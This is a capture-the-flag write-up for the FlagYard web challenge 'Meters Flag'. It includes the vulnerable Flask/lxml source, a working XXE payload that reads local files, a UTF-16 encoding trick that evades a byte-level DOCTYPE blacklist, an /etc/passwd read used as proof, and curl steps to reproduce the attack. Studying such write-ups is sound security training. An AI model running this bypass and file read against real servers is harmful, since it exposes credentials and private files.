# Meters Flag

## Category
Web (FlagYard, easy) — Flask + lxml

## Summary
A BMI calculator that accepts a raw XML body and parses it with
`etree.XMLParser(resolve_entities=True)` — **classic XXE**. The only defence is a substring
blacklist applied to the **raw request bytes**:

```python
xml_data = request.data
if b"<!DOCTYPE" in xml_data or b"+ADwAIQ-ENTITY" in xml_data:
    return "I'm watching you *-*"
parser = etree.XMLParser(resolve_entities=True)
doc = etree.fromstring(xml_data, parser)
weight = doc.xpath('//weight/text()')[0]
...
xml_response = f"<response><height>{height}</height><weight>{weight}</weight>...</response>"
```

`+ADwAIQ-ENTITY` is the UTF-7 rendering of `<!ENTITY`, so the author expected UTF-7 — but the check
only ever sees raw bytes. Encoding the whole document as **UTF-16 (BOM + a NUL after every ASCII
byte)** hides `<!DOCTYPE` from the filter while lxml switches decoder from the BOM and parses
normally. `resolve_entities=True` then expands the external entity and the app reflects the file
contents inside `<weight>`.

**Flag (this instance): `FlagY{15c9cc7eeaf23e33384d2a4be3084b90}`** — the public writeup's
`FlagY{d44193750f0091f542ee366087a38fc6}` is a different instance.

## Steps
1. The challenge ships `metersflag.zip` → `metersflag.py` (source above).
2. `POST /` sends `Content-Type: application/xml` with the raw payload; the front end
   (`/static/script.js`) builds `<data><weight>..</weight><height>..</height></data>`, which shows
   the exact element names the handler XPaths.
3. Payload (encoded as UTF-16 so the blacklist never sees `<!DOCTYPE`):
   ```xml
   <?xml version="1.0" encoding="UTF-16"?>
   <!DOCTYPE data [
     <!ENTITY xxe SYSTEM "file:///app/flag.txt">
   ]>
   <data><weight>&xxe;</weight><height>170</height></data>
   ```
4. Response: `<response><height>170</height><weight>FlagY{...}</weight><result>BMI: 0.00
   (Underweight)</result></response>` — the `float()` conversion fails on the flag text, but the echo
   happens *after* the maths, so the value is still reflected.

## Verification
| check | result |
|---|---|
| control: same XXE in UTF-8 | **blocked** → `I'm watching you *-*` (the filter is real; the encoding is what worked) |
| read 1: **UTF-16** XXE → `file:///app/flag.txt` | `FlagY{15c9cc7eeaf23e33384d2a4be3084b90}` (200, 138 B) |
| read 2: **UTF-32** XXE (independent decoder path) | same flag |
| arbitrary-file proof: UTF-16 XXE → `file:///etc/passwd` | `root:x:0:0:root:/root:/bin/bash` … — a genuine file read, not a flag-specific echo |
| negative control: entity → nonexistent path | `400 Invalid XML data` — the file must exist, so the hit cannot be a canned string |

## Reproduce
```bash
cd FLAG_YARD/MetersFlag
python3 solve_metersflag_local.py http://k23cb3ed9be5ca4145b79cab0f5dab33a.playat.flagyard.com
# manual:
#   body = PAYLOAD.encode("utf-16"); curl -s -X POST http://<host>/ \
#          -H 'Content-Type: application/xml' --data-binary @body.bin
```
Public reference in `extracted/`: `fares_solve_meters.py`, `fares_Meters_Flag_Writeup.md`
(same UTF-16 bypass; its flag is another instance's). Shipped source: `extracted/src/metersflag.py`.

## Techniques
`XxeReflectedFileRead` (`resolve_entities=True`) · `RawByteBlacklistBypassViaEncoding`
(UTF-16/UTF-32 with BOM) · `ReflectedEntityEchoAfterFailedConversion`.

## Flag
FlagY{15c9cc7eeaf23e33384d2a4be3084b90}
